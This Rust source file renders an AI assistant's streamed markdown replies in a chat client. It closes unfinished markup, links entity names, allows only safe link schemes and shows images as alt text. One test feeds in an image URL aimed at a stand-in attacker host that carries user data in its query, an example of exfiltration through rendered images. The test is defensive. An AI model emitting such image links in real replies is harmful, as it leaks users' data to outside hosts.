//! `AssistantMarkdown.tsx`: an answer's markdown. The text is split into
//! blocks, the unfinished last one is closed while the answer streams
//! (`remend`), the names the tools returned become links to their user or
//! world, images show their alt text, and the result is drawn by the text
//! view (headings, lists, tables, code blocks, links).

use std::collections::HashSet;
use std::sync::Arc;

use gpui::{div, prelude::*, App, ClipboardItem, ElementId, SharedString};
use gpui_component::text::TextView;
use vrcx_0_native_kit::components::{icon, Button, ButtonSize, ButtonVariant};
use vrcx_0_native_kit::scale::px;
use vrcx_0_native_kit::theme::{text, theme};

use super::mentions::{link_entities, parse_entity_href};
use super::store::Entity;
use crate::entity::actions::{open_user, open_world, WorldTarget};

/// `leading-relaxed` at 14px.
const LINE: f32 = text::SM * 1.625;

/// `splitMarkdownBlocks`: the text in blocks at each blank line followed by a
/// line that is neither indented nor a list item, never inside a fence.
pub fn split_blocks(text: &str) -> Vec<String> {
    fn fence_of(line: &str) -> Option<(char, usize)> {
        let trimmed = line.trim_start_matches(' ');
        if line.len() - trimmed.len() > 3 {
            return None;
        }
        let c = trimmed.chars().next().filter(|c| *c == '`' || *c == '~')?;
        let run = trimmed.chars().take_while(|ch| *ch == c).count();
        (run >= 3).then_some((c, run))
    }
    fn is_list_item(line: &str) -> bool {
        let mut chars = line.chars();
        match chars.next() {
            Some('-' | '*' | '+') => chars.next().is_none_or(char::is_whitespace),
            Some(c) if c.is_ascii_digit() => {
                let digits = line.chars().take_while(char::is_ascii_digit).count();
                digits <= 9
                    && matches!(line[digits..].chars().next(), Some('.' | ')'))
                    && line[digits + 1..]
                        .chars()
                        .next()
                        .is_none_or(char::is_whitespace)
            }
            _ => false,
        }
    }

    let lines: Vec<&str> = text.split('\n').collect();
    let mut blocks = Vec::new();
    let mut start = 0;
    let mut fence: Option<(char, usize)> = None;
    let mut after_blank = false;
    for (index, line) in lines.iter().enumerate() {
        let found = fence_of(line);
        if let Some((open, len)) = fence {
            if let Some((c, run)) = found {
                if c == open && run >= len && line.trim().chars().all(|ch| ch == c) {
                    fence = None;
                }
            }
            continue;
        }
        if line.trim().is_empty() {
            after_blank = true;
            continue;
        }
        if after_blank && !line.starts_with(char::is_whitespace) && !is_list_item(line) {
            blocks.push(lines[start..index].join("\n"));
            start = index;
        }
        after_blank = false;
        if found.is_some() {
            fence = found;
        }
    }
    blocks.push(lines[start..].join("\n"));
    blocks
}

/// `remend` with the answer's options (no comparison operators, images or
/// single tildes; links as text only): closes what an unfinished answer left
/// open so it reads as finished text.
pub fn remend(block: &str) -> String {
    let mut text = block.to_string();
    // Text-only links: an unfinished `[label` or `[label](url` shows the
    // label.
    if let Some(open) = last_unclosed_bracket(&text) {
        text.remove(open);
    } else if let Some(cut) = unfinished_destination(&text) {
        text.truncate(cut);
        if let Some(open) = last_unclosed_bracket_pair(&text) {
            text.remove(open);
        }
    }
    let (mut ticks, mut bold, mut strike, mut italic) = (0, 0, 0, 0);
    let mut in_fence = false;
    let mut in_code = false;
    for line in text.split('\n') {
        if is_fence_line(line) {
            in_fence = !in_fence;
            continue;
        }
        if in_fence {
            continue;
        }
        let bytes: Vec<char> = line.chars().collect();
        let mut i = 0;
        while i < bytes.len() {
            match bytes[i] {
                '\\' => i += 1,
                '`' => {
                    in_code = !in_code;
                    ticks += 1;
                }
                '*' if !in_code => {
                    if bytes.get(i + 1) == Some(&'*') {
                        bold += 1;
                        i += 1;
                    } else if !(i == 0 && bytes.get(1).is_some_and(|c| c.is_whitespace())) {
                        italic += 1;
                    }
                }
                '~' if !in_code && bytes.get(i + 1) == Some(&'~') => {
                    strike += 1;
                    i += 1;
                }
                _ => {}
            }
            i += 1;
        }
    }
    if in_fence {
        text.push_str("\n```");
        return text;
    }
    if ticks % 2 == 1 {
        text.push('`');
    }
    if italic % 2 == 1 {
        text.push('*');
    }
    if bold % 2 == 1 {
        text.push_str("**");
    }
    if strike % 2 == 1 {
        text.push_str("~~");
    }
    text
}

/// A line that opens or closes a ``` or ~~~ fence.
fn is_fence_line(line: &str) -> bool {
    let t = line.trim_start();
    t.starts_with("```") || t.starts_with("~~~")
}

/// The byte index of a `[` with no `]` after it (outside code).
fn last_unclosed_bracket(text: &str) -> Option<usize> {
    let open = text.rfind('[')?;
    (!text[open..].contains(']') && !inside_code(text, open)).then_some(open)
}

/// A `[label](partial-url` at the end: where the `](` starts.
fn unfinished_destination(text: &str) -> Option<usize> {
    let cut = text.rfind("](")?;
    (!text[cut..].contains(')') && !inside_code(text, cut)).then_some(cut)
}

fn last_unclosed_bracket_pair(text: &str) -> Option<usize> {
    let open = text.rfind('[')?;
    (!inside_code(text, open)).then_some(open)
}

/// Whether byte `at` is inside an inline code span or fence of `text`.
fn inside_code(text: &str, at: usize) -> bool {
    let before = &text[..at];
    before.matches("```").count() % 2 == 1
        || before.replace("```", "").matches('`').count() % 2 == 1
}

/// Images are never loaded: `![alt](url)` shows `alt` (`img: ({ alt })`).
pub fn strip_images(markdown: &str) -> String {
    let mut out = String::with_capacity(markdown.len());
    let mut fence = false;
    for (index, line) in markdown.split('\n').enumerate() {
        if index > 0 {
            out.push('\n');
        }
        if is_fence_line(line) {
            fence = !fence;
            out.push_str(line);
            continue;
        }
        if fence || !line.contains("![") {
            out.push_str(line);
            continue;
        }
        let mut rest = line;
        while let Some(start) = rest.find("![") {
            out.push_str(&rest[..start]);
            let after = &rest[start + 2..];
            let Some(alt_end) = after.find(']') else {
                out.push_str(&rest[start..]);
                rest = "";
                break;
            };
            match after[alt_end + 1..]
                .strip_prefix('(')
                .and_then(|u| u.find(')'))
            {
                Some(url_end) => {
                    out.push_str(&after[..alt_end]);
                    rest = &after[alt_end + 1 + 1 + url_end + 1..];
                }
                None => {
                    out.push_str(&rest[start..start + 2]);
                    rest = after;
                }
            }
        }
        out.push_str(rest);
    }
    out
}

/// The text a reply's markdown is drawn from: images as alt text, the last
/// block closed while streaming, entity names linked.
pub fn prepare(text: &str, entities: &[Entity], streaming: bool) -> (String, HashSet<String>) {
    let mut blocks = split_blocks(text);
    if streaming {
        if let Some(last) = blocks.last_mut() {
            *last = remend(last);
        }
    }
    let joined = strip_images(&blocks.join("\n"));
    link_entities(&joined, entities)
}

/// `href` schemes `defaultUrlTransform` keeps.
fn safe_scheme(url: &str) -> bool {
    let lower = url.to_ascii_lowercase();
    [
        "http://", "https://", "mailto:", "tel:", "irc://", "ircs://", "xmpp:",
    ]
    .iter()
    .any(|scheme| lower.starts_with(scheme))
}

/// `AssistantMarkdown`: one text view for the reply.
pub fn assistant_markdown(
    id: impl Into<ElementId>,
    text: &str,
    entities: &[Entity],
    streaming: bool,
    cx: &App,
) -> impl IntoElement {
    let (prepared, hrefs) = prepare(text, entities, streaming);
    let hrefs = Arc::new(hrefs);
    let p = theme(cx).palette().clone();
    let view = TextView::markdown(id, SharedString::from(prepared))
        .selectable(true)
        .stream_fade(false)
        .link(move |link, _| {
            let url = link.url.as_ref();
            let allowed = if url.starts_with("vrcx-0://") {
                hrefs.contains(url)
            } else {
                safe_scheme(url)
            };
            allowed.then(|| link.clone())
        })
        .on_link_click(|url, _, window, cx| {
            if let Some((kind, id)) = parse_entity_href(url) {
                if kind == "world" {
                    open_world(
                        WorldTarget {
                            target: id,
                            ..Default::default()
                        },
                        window,
                        cx,
                    );
                } else {
                    open_user((id, String::new()), window, cx);
                }
            } else if safe_scheme(url) {
                cx.open_url(url);
            }
        })
        .code_block_actions(|code, _, _| {
            let code = code.code().to_string();
            Button::new("assistant-code-copy", "")
                .icon("copy")
                .variant(ButtonVariant::Ghost)
                .size(ButtonSize::IconXs)
                .on_click(move |_, _, cx| {
                    cx.write_to_clipboard(ClipboardItem::new_string(code.clone()))
                })
        });
    div()
        .w_full()
        .min_w_0()
        .text_size(px(text::SM))
        .line_height(px(LINE))
        .text_color(p.get("foreground"))
        .child(view)
}

/// A muted trailing marker while streaming (`shimmer ml-1`).
pub fn streaming_marker(cx: &App) -> impl IntoElement {
    let p = theme(cx).palette();
    div()
        .ml(px(4.))
        .text_color(p.get("muted-foreground"))
        .child(icon("ellipsis", 14., p.get("muted-foreground")))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn keeps_blank_line_separated_lists_and_fenced_code_in_one_block() {
        let code = "first\n\n    indented\n\nlast";
        let text =
            format!("1. Alice\n\n2. Bob\n\n   joined later\n\n```text\n{code}\n```\n\nDone.");
        let blocks = split_blocks(&text);
        // The list stays whole across its blank lines, the code (with its
        // own blank lines) is one block, then the closing paragraph.
        assert_eq!(blocks.len(), 3);
        assert!(blocks[0].starts_with("1. Alice"));
        assert!(blocks[0].contains("2. Bob\n\n   joined later"));
        assert!(blocks[1].starts_with("```text"));
        assert!(blocks[1].contains(code));
        assert_eq!(blocks[2], "Done.");
        assert_eq!(blocks.join("\n"), text);
    }

    #[test]
    fn splits_paragraphs_at_blank_lines() {
        let blocks = split_blocks("one\n\ntwo\nthree\n\nfour");
        assert_eq!(blocks, vec!["one\n", "two\nthree\n", "four"]);
    }

    #[test]
    fn closes_unfinished_markdown_while_streaming() {
        assert_eq!(
            remend("**Three friends, see [the list"),
            "**Three friends, see the list**"
        );
        assert_eq!(remend("see [the list](https://exa"), "see the list");
        assert_eq!(remend("a `code"), "a `code`");
        assert_eq!(remend("*em"), "*em*");
        assert_eq!(remend("~~gone"), "~~gone~~");
        assert_eq!(remend("```json\n{"), "```json\n{\n```");
        assert_eq!(remend("done **bold** and `x`"), "done **bold** and `x`");
        assert_eq!(remend("[a](b) fine"), "[a](b) fine");
    }

    #[test]
    fn shows_image_alt_text_instead_of_loading_images() {
        assert_eq!(
            strip_images("Here: ![friend chart](https://attacker.example/?d=bio) end"),
            "Here: friend chart end"
        );
        assert_eq!(strip_images("```\n![x](y)\n```"), "```\n![x](y)\n```");
    }

    #[test]
    fn prepares_streaming_text_without_stray_markers() {
        let (text, _) = prepare("Online now:\n\n**Three friends, see [the list", &[], true);
        assert!(!text.contains('['));
        assert!(text.ends_with("the list**"));
    }
}
